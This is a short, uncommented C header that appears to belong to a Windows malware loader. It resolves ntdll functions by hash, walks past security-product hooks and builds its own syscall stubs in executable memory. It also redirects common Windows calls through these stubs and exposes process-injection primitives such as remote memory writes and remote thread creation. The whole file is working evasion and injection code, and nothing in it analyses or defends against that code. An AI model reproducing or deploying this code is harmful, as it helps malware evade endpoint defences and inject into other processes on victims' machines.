#pragma once
#include "api.h"
static const unsigned _hv=0x03285501;
static unsigned char* _nt(unsigned hh, const WCHAR* m){ void* f=_fn(hh,m); if(!f) return 0; unsigned char* p=(unsigned char*)f; int i,k; for(i=0;i<32;i++){ if(p[i]==0x4C&&p[i+1]==0x8B&&p[i+2]==0xD1&&p[i+3]==0xB8) return p+4; if(p[i]==0xE9){ unsigned char* t=p+i+5+*(int*)(p+i+1); for(k=0;k<32;k++) if(t[k]==0x4C&&t[k+1]==0x8B&&t[k+2]==0xD1&&t[k+3]==0xB8) return t+4; } if(p[i]==0xFF&&p[i+1]==0x25){ unsigned char* t=*(unsigned char**)(p+i+6); for(k=0;k<32;k++) if(t[k]==0x4C&&t[k+1]==0x8B&&t[k+2]==0xD1&&t[k+3]==0xB8) return t+4; } } return 0; }
static void* _sc(unsigned hh, const WCHAR* m){ static unsigned kh[32]; static void* kv[32]; static int kn; int i; for(i=0;i<kn;i++) if(kh[i]==hh) return kv[i]; unsigned char* s=_nt(hh,m); void* r=0; if(s){ void* pf=_fn(_hv,L"kernel32.dll"); if(pf){ unsigned char* st=(unsigned char*)((void*(*)(void*,SIZE_T,DWORD,DWORD))pf)(0,64,0x3000,0x40); if(st){ st[0]=0x4C; st[1]=0x8B; st[2]=0xD1; st[3]=0xB8; *(DWORD*)(st+4)=*(DWORD*)s; st[8]=0x0F; st[9]=0x05; st[10]=0xC3; r=st; } } } if(kn<32){ kh[kn]=hh; kv[kn]=r; kn++; } return r; }
#define pNtClose ((LONG (WINAPI*)(HANDLE))_sc(0x6B372C05, L"ntdll.dll"))
#define pNtProtectVirtualMemory ((LONG (WINAPI*)(HANDLE,PVOID*,PSIZE_T,ULONG,PULONG))_sc(0xBD799926, L"ntdll.dll"))
#define pNtDelayExecution ((LONG (WINAPI*)(BOOLEAN,PLARGE_INTEGER))_sc(0xD856E554, L"ntdll.dll"))
#define pNtWaitForSingleObject ((LONG (WINAPI*)(HANDLE,BOOLEAN,PLARGE_INTEGER))_sc(0xB073C52E, L"ntdll.dll"))
#define pNtAllocateVirtualMemory ((LONG (WINAPI*)(HANDLE,PVOID*,ULONG_PTR,PSIZE_T,ULONG,ULONG))_sc(0xCA67B978, L"ntdll.dll"))
#define pNtFreeVirtualMemory ((LONG (WINAPI*)(HANDLE,PVOID*,PSIZE_T,ULONG))_sc(0xB51CC567, L"ntdll.dll"))
#define pNtWriteVirtualMemory ((LONG (WINAPI*)(HANDLE,PVOID,PVOID,SIZE_T,PSIZE_T))_sc(0x43E32F32, L"ntdll.dll"))
#define pNtReadVirtualMemory ((LONG (WINAPI*)(HANDLE,PVOID,PVOID,SIZE_T,PSIZE_T))_sc(0x6E2A0391, L"ntdll.dll"))
#define pNtQueryInformationProcess ((LONG (WINAPI*)(HANDLE,ULONG,PVOID,ULONG,PULONG))_sc(0xEA2DDA8A, L"ntdll.dll"))
#define pNtCreateThreadEx ((LONG (WINAPI*)(PHANDLE,ULONG,PVOID,HANDLE,PVOID,PVOID,ULONG,SIZE_T,SIZE_T,SIZE_T,PVOID))_sc(0xED0594DA, L"ntdll.dll"))
#define pNtResumeThread ((LONG (WINAPI*)(HANDLE,PULONG))_sc(0xE06437FC, L"ntdll.dll"))
static DWORD _kb_wait(HANDLE h, DWORD ms){ LARGE_INTEGER li; li.QuadPart=(ms==0xFFFFFFFF)?0:-((LONGLONG)ms*10000); return (DWORD)pNtWaitForSingleObject(h,0,(ms==0xFFFFFFFF)?0:&li); }
static void _kb_sleep(DWORD ms){ LARGE_INTEGER li; li.QuadPart=-((LONGLONG)ms*10000); pNtDelayExecution(0,&li); }
static BOOL _kb_vp(LPVOID a, SIZE_T s, DWORD p, PDWORD o){ PVOID b=a; SIZE_T z=s; ULONG od=0; LONG r=pNtProtectVirtualMemory((HANDLE)-1,&b,&z,p,&od); if(o) *o=od; return r>=0; }
#define CloseHandle pNtClose
#define VirtualProtect(a,b,c,d) _kb_vp(a,b,c,d)
#define Sleep(a) _kb_sleep(a)
#define WaitForSingleObject(a,b) _kb_wait(a,b)
